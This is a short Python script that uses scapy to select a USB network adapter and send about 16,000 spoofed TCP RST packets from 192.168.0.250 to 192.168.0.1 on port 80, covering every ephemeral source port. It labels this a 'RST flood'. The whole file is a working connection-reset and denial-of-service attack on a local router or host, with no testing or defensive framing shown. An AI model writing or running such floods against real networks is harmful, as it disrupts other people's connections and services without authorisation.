from scapy.all import *
import time
dev=None
for k,v in conf.ifaces.items():
    if 'NX USB' in str(v.description) or 'NX USB' in str(v.name): dev=v; break
rmac='56:aa:a5:5a:7d:e8'
smac=dev.mac
print('sending RST flood')
pkts=[Ether(src=smac,dst=rmac)/IP(src='192.168.0.250',dst='192.168.0.1')/TCP(sport=p,dport=80,flags='R',seq=0) for p in range(49152,65536)]
sendp(pkts, iface=dev, verbose=False, inter=0.0005)
time.sleep(1)
print('done')
